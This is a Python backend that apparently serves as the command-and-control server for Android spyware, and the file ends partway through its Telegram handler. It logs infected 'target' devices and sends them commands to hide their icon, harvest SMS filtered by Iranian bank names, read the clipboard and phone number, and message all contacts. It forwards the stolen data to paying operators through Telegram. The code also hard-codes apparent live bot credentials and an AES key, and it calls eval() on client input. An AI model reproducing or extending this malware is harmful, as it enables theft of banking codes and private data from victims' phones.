# main.py — Adams unified backend (single file)
# Auto-detects public domain on Railway / Render / Koyeb / Fly.
# Only BOT_TOKEN is required. ADMIN_ID optional.

import os

# ═════════════════════════════════════════════════════════════════════════════
#  CONFIG — only BOT_TOKEN is required
# ═════════════════════════════════════════════════════════════════════════════

BOT_TOKEN    = os.getenv("BOT_TOKEN", "9203233761:AAH9cI75oQJzIHplHtRma6ZHbHfabQlTzmk")
API_ID       = int(os.getenv("API_ID", "32570350"))
API_HASH     = os.getenv("API_HASH", "9dd2795b6050236a6e8642595e06ded1")
ADMIN_ID     = os.getenv("ADMIN_ID", "")          # optional — empty = admin commands disabled

AES_SECRET   = os.getenv("AES_SECRET", "iM@2020null12345")
DB_HOST      = os.getenv("DB_HOST", "localhost")
DB_NAME      = os.getenv("DB_NAME", "RR-1-0-0")
DEV_USERNAME = os.getenv("DEV_USERNAME", "Hack666M")
APP_VERSION  = os.getenv("APP_VERSION", "1.0.0")
POLL_TIMEOUT = int(os.getenv("POLL_TIMEOUT", "30"))
TASK_TTL     = int(os.getenv("TASK_TTL", "300"))
REQ_TIMEOUT  = int(os.getenv("REQ_TIMEOUT", "40"))

LISTEN_HOST  = os.getenv("LISTEN_HOST", "0.0.0.0")
LISTEN_PORT  = int(os.getenv("PORT", os.getenv("LISTEN_PORT", "8000")))

# ── auto-detect public URL ──
def _detect_public_url() -> str:
    # Railway
    d = os.getenv("RAILWAY_PUBLIC_DOMAIN")
    if d:
        return f"https://{d}".rstrip("/")
    # Render
    d = os.getenv("RENDER_EXTERNAL_URL")
    if d:
        return d.rstrip("/")
    # Koyeb
    d = os.getenv("KOYEB_PUBLIC_DOMAIN")
    if d:
        return f"https://{d}".rstrip("/")
    # Fly
    d = os.getenv("FLY_APP_NAME")
    if d:
        return f"https://{d}.fly.dev".rstrip("/")
    # generic
    d = os.getenv("PUBLIC_URL") or os.getenv("SERVER_URL")
    if d:
        return d.rstrip("/")
    # fallback
    return f"http://127.0.0.1:{LISTEN_PORT}"

SERVER_URL = _detect_public_url()

# ═════════════════════════════════════════════════════════════════════════════
#  END OF CONFIG
# ═════════════════════════════════════════════════════════════════════════════

import json
import time
import base64
import random
import asyncio
import datetime
import threading
from time import sleep
from typing import Optional, Dict, List, Any

import uvicorn
from fastapi import FastAPI, Request, Body
from fastapi.responses import JSONResponse

from telethon import TelegramClient, events, Button
from telethon.errors import MessageTooLongError, MessageNotModifiedError

from pymongo import MongoClient
from Crypto.Cipher import AES
import httpx

# ─────────────────────────────────────────────────────────────────────────────
# 1. ENV WRAPPER
# ─────────────────────────────────────────────────────────────────────────────

class Env:
    token        = BOT_TOKEN
    apiid        = API_ID
    apihash      = API_HASH
    admin        = ADMIN_ID
    base_url     = SERVER_URL
    listen_host  = LISTEN_HOST
    listen_port  = LISTEN_PORT
    aes_secret   = AES_SECRET
    db_host      = DB_HOST
    db_name      = DB_NAME
    dev          = DEV_USERNAME
    app_version  = APP_VERSION
    poll_timeout = POLL_TIMEOUT
    task_ttl     = TASK_TTL
    req_timeout  = REQ_TIMEOUT
    session      = "main"
    parse_mode   = "HTML"

env = Env()

# ─────────────────────────────────────────────────────────────────────────────
# 2. AES
# ─────────────────────────────────────────────────────────────────────────────

def _pad(b: bytes) -> bytes:
    n = 16 - len(b) % 16
    return b + bytes([n]) * n

def _unpad(b: bytes) -> bytes:
    return b[:-b[-1]]

def aes_encrypt(key: str, message: str) -> str:
    iv = os.urandom(16)
    c = AES.new(key.encode(), AES.MODE_CBC, iv)
    return base64.b64encode(iv + c.encrypt(_pad(message.encode()))).decode()

def aes_decrypt(key: str, message: str) -> str:
    raw = base64.b64decode(message)
    c = AES.new(key.encode(), AES.MODE_CBC, raw[:16])
    return _unpad(c.decrypt(raw[16:])).decode()

# ─────────────────────────────────────────────────────────────────────────────
# 3. DATABASE
# ─────────────────────────────────────────────────────────────────────────────

class Database:
    def __init__(self):
        self.conn = MongoClient(env.db_host)

    def insert(self, database, collection, data):
        return self.conn[database][collection].insert_one(data)

    def update(self, database, collection, flt, action, data):
        return self.conn[database][collection].update_one(flt, {action: data})

    def get_document(self, database, collection, flt):
        if self.document_exists(database, collection, flt):
            return self.conn[database][collection].find_one(flt)

    def get_key(self, database, collection, flt, key):
        if self.document_exists(database, collection, flt):
            return self.conn[database][collection].find_one(flt).get(key)

    def get_key_or_default(self, database, collection, flt, key, default):
        if self.document_exists(database, collection, flt):
            return self.conn[database][collection].find_one(flt).get(key, default)
        return default

    def document_exists(self, database, collection, flt):
        return self.conn[database][collection].find_one(flt) is not None

    def get_connection(self, database, collection):
        return self.conn[database][collection]

db = Database()

def is_expired(chat_id):
    rt = get_renew_time(chat_id)
    if not rt:
        return False
    return int(rt) <= int(time.time())

def update_device_token(chat_id, androidid, token):
    flt = {"doc_type": "target", "androidid": androidid, "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"token": token})

def get_device_token(chat_id, androidid):
    flt = {"doc_type": "target", "androidid": androidid, "chat_id": str(chat_id)}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "token", "topic")

def add_install(chat_id, model, androidid, androidv, carrier, battery,
                ip_address, app_version=env.app_version):
    data = {
        "doc_type": "target",
        "app_version": app_version,
        "chat_id": str(chat_id),
        "model": model,
        "androidid": androidid,
        "androidv": androidv,
        "carrier": carrier,
        "battery": battery,
        "unix_time": time.time(),
        "strf_time": datetime.datetime.fromtimestamp(time.time()).strftime("%Y-%m-%d %H:%M:%S"),
        "ip_address": ip_address,
        "tags": [],
    }
    return db.insert(env.db_name, str(chat_id), data)

def is_port_enabled(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    enabled = db.get_key_or_default(env.db_name, str(chat_id), flt, "enable", False)
    return bool(enabled) and not is_expired(str(chat_id))

def get_order_time(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    return db.get_key(env.db_name, str(chat_id), flt, "order_time")

def get_renew_time(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    return db.get_key(env.db_name, str(chat_id), flt, "renew_time")

def get_tags(chat_id, androidid):
    flt = {"doc_type": "target", "androidid": androidid}
    data = db.get_key_or_default(env.db_name, str(chat_id), flt, "tags", [])
    return "  ".join(data) if data else " "

def add_tag(chat_id, androidid, tag):
    flt = {"doc_type": "target", "androidid": androidid, "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$push", {"tags": tag})

def get_first_ip(chat_id, androidid):
    flt = {"doc_type": "target", "androidid": androidid}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "ip_address", "not found")

def get_attached_id_from_origin_id(chat_id):
    flt = {"doc_type": "info", "origin_id": str(chat_id)}
    return db.get_key(env.db_name, str(chat_id), flt, "attached_id")

def get_install_strf_time(chat_id, androidid):
    flt = {"doc_type": "target", "chat_id": str(chat_id), "androidid": androidid}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "strf_time", "not found")

def block_ip(chat_id, ip):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$push", {"ip_block_list": ip})

def unblock_ip(chat_id, ip):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$pull", {"ip_block_list": ip})

def is_ip_in_blocklist(chat_id, ip):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    bl = db.get_key_or_default(env.db_name, str(chat_id), flt, "ip_block_list", [])
    return ip in bl

def get_ip_block_list(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "ip_block_list", [])

def get_webview(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    return db.get_key(env.db_name, str(chat_id), flt, "webview")

def change_webview(chat_id, webview):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"webview": webview})

def get_target(chat_id, androidid):
    flt = {"doc_type": "target", "androidid": androidid, "chat_id": str(chat_id)}
    return db.get_document(env.db_name, str(chat_id), flt)

def get_target_list(chat_id):
    flt = {"doc_type": "target", "chat_id": str(chat_id)}
    conn = db.get_connection(env.db_name, str(chat_id))
    return list(conn.find(flt))

def get_target_count(chat_id):
    return len(get_target_list(chat_id=chat_id))

def target_exists(chat_id, androidid):
    flt = {"doc_type": "target", "chat_id": str(chat_id), "androidid": androidid}
    return bool(db.get_key_or_default(env.db_name, str(chat_id), flt, "model", False))

def get_port_token(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "token", env.token)

def update_port_token(chat_id, token):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"token": token})

def permit_port(chat_id, days, token):
    now = datetime.datetime.now()
    now_u = int(time.mktime(now.timetuple()))
    renew_u = int(time.mktime((now + datetime.timedelta(days=days)).timetuple()))
    data = {
        "doc_type": "info",
        "chat_id": str(chat_id),
        "order_time": str(now_u),
        "renew_time": str(renew_u),
        "webview": "https://google.com",
        "enable": True,
        "origin_id": str(chat_id),
        "attached_id": str(chat_id),
        "ip_block_list": [],
        "token": token,
    }
    return db.insert(env.db_name, str(chat_id), data)

def add_day_port(chat_id, days):
    now = datetime.datetime.now()
    renew_u = int(time.mktime((now + datetime.timedelta(days=days)).timetuple()))
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"renew_time": str(renew_u)})

def enable_port(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"enable": True})

def disable_port(chat_id):
    flt = {"doc_type": "info", "chat_id": str(chat_id)}
    db.update(env.db_name, str(chat_id), flt, "$set", {"enable": False})

def set_target_phone(chat_id, androidid, phone):
    flt = {"doc_type": "target", "chat_id": str(chat_id), "androidid": androidid}
    db.update(env.db_name, str(chat_id), flt, "$set", {"phone": str(phone)})

def get_target_phone(chat_id, androidid):
    flt = {"doc_type": "target", "chat_id": str(chat_id), "androidid": androidid}
    return db.get_key_or_default(env.db_name, str(chat_id), flt, "phone", "Not yet found !")

# ─────────────────────────────────────────────────────────────────────────────
# 4. TASK QUEUE
# ─────────────────────────────────────────────────────────────────────────────

class TaskQueue:
    def __init__(self):
        self._lock = threading.Lock()
        self._queues: Dict[str, List[Dict[str, Any]]] = {}
        self._results: Dict[str, Dict[str, Any]] = {}

    def push(self, chat_id: str, data: Dict[str, Any]) -> str:
        tid = f"{int(time.time()*1000)}-{os.urandom(4).hex()}"
        task = {"id": tid, "action": data.get("action"), "payload": data,
                "created_at": time.time(), "delivered": False}
        with self._lock:
            self._queues.setdefault(str(chat_id), []).append(task)
        return tid

    def pop_all(self, chat_id: str, androidid: Optional[str] = None):
        now = time.time()
        ttl = env.task_ttl
        with self._lock:
            q = self._queues.get(str(chat_id), [])
            fresh = []
            for t in q:
                if t["delivered"]: continue
                if now - t["created_at"] > ttl:
                    t["delivered"] = True; continue
                aid = t["payload"].get("androidid")
                if androidid and aid and aid != androidid: continue
                t["delivered"] = True; fresh.append(t)
            self._queues[str(chat_id)] = q
        return fresh

    def put_result(self, chat_id, task_id, result):
        with self._lock:
            self._results.setdefault(str(chat_id), {})[task_id] = {
                "result": result, "ts": time.time()}

queue = TaskQueue()

# ─────────────────────────────────────────────────────────────────────────────
# 5. HTTP + helpers
# ─────────────────────────────────────────────────────────────────────────────

http = httpx.Client(limits=httpx.Limits(max_connections=None,
                                        max_keepalive_connections=None,
                                        keepalive_expiry=300))

def is_user_in_channel(user_id):
    data = {"user_id": user_id, "chat_id": f"@{env.dev}"}
    url = f"https://api.telegram.org/bot{env.token}/getChatMember"
    try:
        d = http.post(url, json=data).json()
        if d.get("ok"):
            return d["result"]["status"] != "left"
    except Exception:
        pass
    return False

def send_message(chat_id, text, reply_markup):
    data = {"reply_markup": eval(str(reply_markup)), "chat_id": str(chat_id),
            "text": text, "parse_mode": env.parse_mode}
    token = get_port_token(chat_id)
    while True:
        try:
            resp = http.post(f"https://api.telegram.org/bot{token}/sendMessage",
                             headers={"Content-Type": "application/json"},
                             json=data, timeout=env.req_timeout).json()
        except Exception:
            break
        if resp.get("ok"): break
        elif resp.get("error_code") == 429:
            sleep(int(resp["parameters"]["retry_after"]))
        else: break
    return resp

def send_push(data, token):
    chat_id = data.get("chat_id")
    if not chat_id: return
    if "androidid" not in data and token and token != "topic":
        data["androidid"] = token
    queue.push(str(chat_id), data)

def add_background_task(func, *args):
    threading.Thread(target=func, args=args).start()

def unix_to_datetime(unix_timestamp):
    dt = datetime.datetime.fromtimestamp(int(unix_timestamp))
    return dt.strftime("%Y-%m-%d %H:%M:%S")

# ─────────────────────────────────────────────────────────────────────────────
# 6. BUTTON BUILDERS (English)
# ─────────────────────────────────────────────────────────────────────────────

def open_panel_now(androidid, ip):
    return {"inline_keyboard": [
        [{"text": "🎛 Open Device Panel", "callback_data": f"open_{androidid}"}],
        [{"text": "❌ Block IP", "callback_data": f"block_{ip}"}],
    ]}

def open_panel_now3(androidid):
    return {"inline_keyboard": [
        [{"text": "🎛 Open Device Panel", "callback_data": f"open_{androidid}"}],
    ]}

def send_sms_button(back_data):
    return [[Button.inline("➕ Send New", "generate")],
            [Button.inline("🔙 Back", "back")]]

def all_sms_button(androidid):
    return {"inline_keyboard": [
        [{"text": "💤 All SMS (Saderat)", "callback_data": f"saderat_{androidid}"}],
        [{"text": "💳 All SMS (Mellat)", "callback_data": f"mellat_{androidid}"}],
        [{"text": "💳 All SMS (Tejarat)", "callback_data": f"tejarat_{androidid}"}],
    ]}

def start_menu(chat_id):
    return [[Button.inline("🌐 Ping All", "ping"),
             Button.inline("🎛 Hide All", "hide")],
            [Button.inline("📫 SMS Bomber", "smsbomber")],
            [Button.inline("📩 Notification Settings", "notification"),
             Button.inline("⚡️ Get APK", "getapk")],
            [Button.inline("📊 Port Info", "portinfo")],
            [Button.inline("🔇 Vibrate All", "vibrate"),
             Button.inline("🔉 Normal All", "normal")],
            [Button.inline("📝 Device List", "install_list")],
            [Button.inline("🌐 WebView", "webview"),
             Button.inline(get_webview(get_attached_id_from_origin_id(chat_id)) or "https://",
                           "webviewaddress")],
            [Button.inline("📶 Check Host", "check-host")],
            [Button.inline("📱 Devices Count", "usrcount"),
             Button.inline(str(get_target_count(chat_id)), "usrcount2")],
            [Button.url("⚡️ Support", url=f"https://t.me/{env.dev}")]]

def target_menu():
    return [
        [Button.inline("🌐 Ping", "pingone"), Button.inline("🎛 Hide", "hideone")],
        [Button.inline("✉️ Send SMS", "sendsms")],
        [Button.inline("📡 All SMS", "allsms"), Button.inline("📨 Last SMS", "lastsms")],
        [Button.inline("♻️ Refresh Data", "refresh_data")],
        [Button.inline("☎️ Get Phone", "getphone"), Button.inline("⚡️ Full Info", "fullinfo")],
        [Button.inline("📱 Offline Mode ON", "off_mode_on"),
         Button.inline("📱 Offline Mode OFF", "off_mode_off")],
        [Button.inline("📱 Change Icon", "changeicon")],
        [Button.inline("🔇 Vibrate", "vibrateone"), Button.inline("🔉 Normal", "normalone")],
        [Button.inline("📝 Add Tag", "addtag")],
        [Button.inline("📋 Get Clipboard", "get_clipboard"),
         Button.inline("📝 Set Clipboard", "set_clipboard")],
        [Button.inline("☎️ Send to Contacts", "sendmessagecontacts")],
        [Button.inline("🎫 Send to All Contacts", "allcontact"),
         Button.inline("🛠 Unhide", "unhideone")],
        [Button.inline("➕ Back", "back")],
    ]

def select_sms_kind(back_data):
    return [[Button.inline("📥 Inbox", "inbox"),
             Button.inline("📤 Sent", "sent")],
            [Button.inline("📂 All Messages", "all")],
            [Button.inline("🔙 Back", back_data)]]

def back(back_data):
    return [[Button.inline("🔙 Back", back_data)]]

def confirm(back_data):
    return [[Button.inline("✅ Yes", "yes"), Button.inline("❌ No", "no")],
            [Button.inline("🔙 Back", back_data)]]

def notification_menu(chat_id):
    return [[Button.inline("⚡️ Notification Config", "npr"),
             Button.inline("False", "useNotification")],
            [Button.inline("📬 Send Push", "sendPush")],
            [Button.inline("🔙 Back", "back")]]

def list_apk():
    return [[Button.inline("⚡️ Saderat", "saham")],
            [Button.inline("⚡️ Eblagh", "eblagh")],
            [Button.inline("⚡️ Game", "game")],
            [Button.inline("⚡️ Custom", "custom")],
            [Button.inline("🔙 Back", "back")]]

def config_option():
    return [[Button.inline("⚡️ Local Mode", "config_local")],
            [Button.inline("⚡️ Remote Mode", "config_remote")],
            [Button.inline("🔙 Back", "back")]]

def change_icon_menu(back_data):
    return [[Button.inline("🌐 Chrome Icon", "chrome")],
            [Button.inline("🔰 Google Play Icon", "googleplay")],
            [Button.inline("❌ Default", "default")],
            [Button.inline("🔙 Back", back_data)]]

def refresh_list():
    return [[Button.inline("♻️ Refresh List", "refresh")],
            [Button.inline("🔙 Back", "back")]]

def open_panel_now2():
    return [[Button.inline("⚡️ Panel Opened!", "back")]]

def go_to_support():
    return [[Button.url("🛡 Support", url=f"https://t.me/{env.dev}")]]

def get_flag_emoji(country_code):
    try:
        return "".join(chr(ord(c) + 127397) for c in country_code.upper())
    except Exception:
        return ""

def verify_pattern(pattern):
    if pattern.count("-") == 2:
        s, e, o = pattern.split("-")
        if s.isnumeric() and e.isnumeric() and o.isnumeric():
            return True if len(str(o)) <= 80 else -1
        return -2
    return -3

def get_random_from_pattern(pattern):
    s, e, o = pattern.split("-")
    n = 11 - len(s + e)
    return [f"{s}{random.randint(int('1'*n), int('9'*n))}{e}" for _ in range(int(o))]

# ─────────────────────────────────────────────────────────────────────────────
# 7. HANDLER
# ─────────────────────────────────────────────────────────────────────────────

def add_target_phone(chat_id, androidid, phone):
    set_target_phone(chat_id=chat_id, androidid=androidid, phone=phone)
    text = (f"✅ Phone number saved!\n"
            f"📞 Phone: {phone}\n"
            f"🧩 androidid: <code>/set {androidid}</code>")
    send_message(str(chat_id), text, open_panel_now3(androidid))
    return {"status": True, "message": "action handling successfully complete."}

def install(chat_id, model, androidid, androidv, carrier, battery, ip_address,
            app_version, cf_country, cf_ray_id):
    if not is_port_enabled(str(chat_id)):
        return {"status": False, "message": "port is deactived."}
    add_install(chat_id, model, androidid, androidv, carrier, battery,
                ip_address, app_version)
    text = (f"✅ New device installed!\n\n"
            f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
            f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
            f"🧩 Model: {model}\n"
            f"🆔 androidid: <code>/set {androidid}</code>\n"
            f"📱 Android: {androidv}\n"
            f"📶 Carrier: {carrier}\n"
            f"🔋 Battery: {battery} %\n\n"
            f"🌍 Country: {cf_country} {get_flag_emoji(cf_country)}\n"
            f"🔒 Ray ID: <code>{cf_ray_id}</code>\n\n"
            f"📆 Time: <code>{get_install_strf_time(chat_id, androidid)}</code>\n\n"
            f"📎 First IP: <code>{get_first_ip(chat_id, androidid)}</code>\n"
            f"🌐 New IP: <code>{ip_address}</code>\n\n"
            f"⚡️ App Version: <code>{app_version}</code>\n\n"
            f"⚡️ Panel: @{env.dev}")
    send_message(chat_id, text, open_panel_now(androidid, ip_address))
    return {"status": True, "message": "action handling successfully complete."}

def ping(chat_id, androidid):
    if not is_port_enabled(str(chat_id)):
        return {"status": False, "message": "port is deactived."}
    target = get_target(chat_id, androidid) or {}
    target.pop("_id", None)
    if not os.path.exists(f"{chat_id}/online_list"):
        os.mkdir(f"{chat_id}/online_list")
    open(f"{chat_id}/online_list/{androidid}", "w+").write(json.dumps(target, indent=4))
    return {"status": True, "message": "action handling successfully complete."}

def pingone(chat_id, androidid, battery, state, ip_address, app_version,
            cf_country, cf_ray_id):
    if not is_port_enabled(str(chat_id)):
        return {"status": False, "message": "port is deactived."}
    t = get_target(chat_id, androidid) or {}
    text = (f"✅ Panel Online!\n\n"
            f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
            f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
            f"🧩 Model: {t.get('model')}\n"
            f"🆔 androidid: <code>/set {androidid}</code>\n"
            f"📱 Android: {t.get('androidv')}\n"
            f"📶 Carrier: {t.get('carrier')}\n"
            f"🔋 Battery: {battery} %\n\n"
            f"🌍 Country: {cf_country} {get_flag_emoji(cf_country)}\n"
            f"🔒 Ray ID: <code>{cf_ray_id}</code>\n\n"
            f"📆 Time: <code>{get_install_strf_time(chat_id, androidid)}</code>\n\n"
            f"📎 First IP: <code>{get_first_ip(chat_id, androidid)}</code>\n"
            f"🌐 New IP: <code>{ip_address}</code>\n\n"
            f"🔔 State: <code>{state}</code>\n\n"
            f"⚡️ App Version: <code>{app_version}</code>\n\n"
            f"⚡️ Panel: @{env.dev}")
    send_message(chat_id, text, open_panel_now(androidid, ip_address))
    return {"status": True, "message": "action handling successfully complete."}

def hide(chat_id, androidid, battery, ip_address, state, app_version,
         cf_country, cf_ray_id):
    if not is_port_enabled(str(chat_id)):
        return {"status": False, "message": "port is deactived."}
    t = get_target(chat_id, androidid) or {}
    text = (f"🎛 Device Hidden!\n\n"
            f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
            f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
            f"🧩 Model: {t.get('model')}\n"
            f"🆔 androidid: <code>/set {androidid}</code>\n"
            f"📱 Android: {t.get('androidv')}\n"
            f"📶 Carrier: {t.get('carrier')}\n"
            f"🔋 Battery: {battery} %\n\n"
            f"🌍 Country: {cf_country} {get_flag_emoji(cf_country)}\n"
            f"🔒 Ray ID: <code>{cf_ray_id}</code>\n\n"
            f"📆 Time: <code>{get_install_strf_time(chat_id, androidid)}</code>\n\n"
            f"📎 First IP: <code>{get_first_ip(chat_id, androidid)}</code>\n"
            f"🌐 New IP: <code>{ip_address}</code>\n\n"
            f"🔔 State: <code>{state}</code>\n\n"
            f"⚡️ App Version: <code>{app_version}</code>\n\n"
            f"⚡️ Panel: @{env.dev}")
    send_message(chat_id, text, open_panel_now(androidid, ip_address))
    return {"status": True, "message": "action handling successfully complete."}

def unhide(chat_id, androidid, battery, ip_address, state, app_version,
           cf_country, cf_ray_id):
    if not is_port_enabled(str(chat_id)):
        return {"status": False, "message": "port is deactived."}
    t = get_target(chat_id, androidid) or {}
    text = (f"🎛 Device Unhidden!\n\n"
            f"📝 Tag: [ {get_tags(chat_id, androidid)} ]\n"
            f"☎️ Phone: <code>{get_target_phone(chat_id, androidid)}</code>\n"
            f"🧩 Model: {t.get('model')}\n"
            f"🆔 androidid: <code>/set {androidid}</code>\n"
            f"📱 Android: {t.get('androidv')}\n"
            f"📶 Carrier: {t.get('carrier')}\n"
            f"🔋 Battery: {battery} %\n\n"
            f"🌍 Country: {cf_country} {get_flag_emoji(cf_country)}\n"
            f"🔒 Ray ID: <code>{cf_ray_id}</code>\n\n"
            f"📆 Time: <code>{get_install_strf_time(chat_id, androidid)}</code>\n\n"
            f"📎 First IP: <code>{get_first_ip(chat_id, androidid)}</code>\n"
            f"🌐 New IP: <code>{ip_address}</code>\n\n"
            f"🔔 State: <code>{state}</code>\n\n"
            f"⚡️ App Version: <code>{app_version}</code>\n\n"
            f"⚡️ Panel: @{env.dev}")
    send_message(chat_id, text, open_panel_now(androidid, ip_address))
    return {"status": True, "message": "action handling successfully complete."}

# ─────────────────────────────────────────────────────────────────────────────
# 8. FASTAPI — polling endpoints
# ─────────────────────────────────────────────────────────────────────────────

app = FastAPI()

def _decrypt(encrypted: str) -> dict:
    return eval(aes_decrypt(env.aes_secret, encrypted)
                .replace("true", "True")
                .replace("false", "False")
                .replace("null", "None"))

@app.get("/")
async def _root(request: Request):
    return JSONResponse({"status": True, "service": "adams",
                         "version": env.app_version,
                         "public_url": env.base_url})

@app.post("/register")
async def register(request: Request, body: dict = Body(...)):
    payload = _decrypt(body["encrypted"])
    chat_id = payload["chat_id"]
    androidid = payload["androidid"]
    if not is_port_enabled(chat_id):
        return JSONResponse({"status": False, "message": "port is deactived."}, 403)
    ip = request.client.host
    if is_ip_in_blocklist(chat_id, ip):
        return JSONResponse({"status": False, "message": "ip blocked."}, 403)
    if not target_exists(chat_id, androidid):
        add_install(chat_id=chat_id, model=payload.get("model", ""),
                    androidid=androidid, androidv=payload.get("androidv", ""),
                    carrier=payload.get("carrier", ""),
                    battery=payload.get("battery", 0),
                    ip_address=ip,
                    app_version=payload.get("app_version", env.app_version))
    update_device_token(chat_id, androidid, androidid)
    try:
        install(chat_id=chat_id, model=payload.get("model", ""),
                androidid=androidid, androidv=payload.get("androidv", ""),
                carrier=payload.get("carrier", ""),
                battery=payload.get("battery", 0),
                ip_address=ip,
                app_version=payload.get("app_version", env.app_version),
                cf_country=payload.get("cf_country", "IR"),
                cf_ray_id=payload.get("cf_ray_id", "-"))
    except Exception as e:
        print("install notify err:", e)
    return JSONResponse({"status": True, "message": "registered",
                         "poll_interval": 5})

@app.get("/poll")
async def poll(chat_id: str, androidid: str, token: str):
    if not is_port_enabled(chat_id):
        return JSONResponse({"status": False, "message": "port is deactived."}, 403)
    if not target_exists(chat_id, androidid):
        return JSONResponse({"status": False, "message": "unknown device"}, 404)
    if get_device_token(chat_id, androidid) != token:
        return JSONResponse({"status": False, "message": "bad token"}, 403)
    deadline = time.time() + env.poll_timeout
    while time.time() < deadline:
        tasks = queue.pop_all(chat_id, androidid)
        if tasks:
            return JSONResponse({"status": True, "tasks": tasks})
        await asyncio.sleep(0.5)
    return JSONResponse({"status": True, "tasks": []})

@app.post("/result")
async def result(body: dict = Body(...)):
    payload = _decrypt(body["encrypted"])
    chat_id = payload["chat_id"]
    androidid = payload["androidid"]
    task_id = payload.get("task_id")
    res = payload.get("result", {})
    queue.put_result(chat_id, task_id, res)
    action = res.get("action", "")
    try:
        if action in ("pingone", "ping"):
            pingone(chat_id, androidid, res.get("battery", 0),
                    res.get("state", ""), res.get("ip_address", ""),
                    res.get("app_version", env.app_version),
                    res.get("cf_country", "IR"), res.get("cf_ray_id", "-"))
        elif action in ("hide", "hideone"):
            hide(chat_id, androidid, res.get("battery", 0),
                 res.get("ip_address", ""), res.get("state", ""),
                 res.get("app_version", env.app_version),
                 res.get("cf_country", "IR"), res.get("cf_ray_id", "-"))
        elif action == "unhideone":
            unhide(chat_id, androidid, res.get("battery", 0),
                   res.get("ip_address", ""), res.get("state", ""),
                   res.get("app_version", env.app_version),
                   res.get("cf_country", "IR"), res.get("cf_ray_id", "-"))
        elif action == "getphone":
            if res.get("phone"):
                add_target_phone(chat_id, androidid, res["phone"])
        elif action in ("fullinfo", "get_clipboard", "lastsms", "allsms",
                        "refresh_data", "allcontact"):
            txt = res.get("text") or json.dumps(res, ensure_ascii=False, indent=2)
            send_message(chat_id, txt, open_panel_now3(androidid))
        else:
            if res.get("text"):
                send_message(chat_id, res["text"], open_panel_now3(androidid))
    except Exception as e:
        print("dispatch result err:", e)
    return JSONResponse({"status": True, "message": "result received"})

@app.get("/ping")
async def _ping():
    return JSONResponse({"status": True, "ts": time.time()})

# ─────────────────────────────────────────────────────────────────────────────
# 9. TELEGRAM BOT
# ─────────────────────────────────────────────────────────────────────────────

localinfo = {}

class Step:
    def __init__(self, user_id):
        self.user_id = user_id
        if user_id not in localinfo:
            localinfo[user_id] = {"step": None}
    def set_step(self, data): localinfo[self.user_id]["step"] = data
    def reset_step(self): localinfo[self.user_id]["step"] = None
    def set_data(self, data): localinfo[self.user_id].update(data)
    def get_data(self): return localinfo[self.user_id]
    def get_step(self): return localinfo[self.user_id]["step"]
    def reset_data(self): localinfo[self.user_id] = {"step": None}

ALL_TARGET_ACTIONS = ["hide", "vibrate", "normal"]
SINGLE_TARGET_ACTIONS = ["pingone", "hideone", "vibrateone", "normalone",
                         "unhideone", "allcontact", "get_clipboard",
                         "fullinfo", "lastsms", "off_mode_off", "getphone"]

tg = TelegramClient(env.session, api_id=env.apiid, api_hash=env.apihash,
                    auto_reconnect=True)

def is_admin(user_id) -> bool:
    return bool(env.admin) and str(user_id) == str(env.admin)

@tg.on(events.NewMessage())
async def _newMessage(event):
    if not event.is_group:
        return await event.respond("❌ This bot only works in groups!")
    chat_id = event.chat_id
    text = event.text or ""
    user_id = event.sender.id
    step = Step(chat_id)

    if not is_port_enabled(chat_id=chat_id):
        return await event.respond("❌ Port is disabled!")
    joined = await tg.loop.run_in_executor(None, is_user_in_channel, str(user_id))
    if not joined:
        return await event.reply(
            f"To use this bot, please join our channel.\n\n@{env.dev}")

    if text.startswith("/permit") and is_admin(user_id):
        dest = text.split()[1]; days = int(text.split()[2]); tok = text.split()[3]
        permit_port(dest, days, tok)
        txt = (f"✅ Port activated!\n📅 Order: {unix_to_datetime(get_order_time(dest))}\n"
               f"♻️ Renew: {unix_to_datetime(get_renew_time(dest))}\n"
               f"🆔 chat_id: <code>{dest}</code>\n\n⚡️ @{env.dev}")
        btn = open_panel_now2()
        await tg.send_message(int(chat_id), txt, buttons=btn, parse_mode="html")
        await tg.send_message(int(dest), txt, buttons=btn, parse_mode="html")
        return

    elif text.startswith("/update_token") and is_admin(user_id):
        dest = text.split()[1]; tok = text.split()[2]
        update_port_token(dest, tok)
        return await tg.send_message(int(chat_id),
            f"chat_id: <code>{dest}</code>\nnew Token: <code>{get_port_token(chat_id)}</code>",
            parse_mode="html")

    elif text.startswith("/chat_id"):
        return await tg.send_message(int(chat_id), f"<code>{chat_id}</code>", parse_mode="html")

    elif text.startswith("/unpermit") and is_admin(user_id):
        dest = text.split()[1]; disable_port(dest)
        txt = "❌ Port disabled! Contact support to reactivate."
        btn = go_to_support()
        await tg.send_message(int(chat_id), txt, buttons=btn, parse_mode="html")
        await tg.send_message(int(dest), txt, buttons=btn, parse_mode="html")
        return

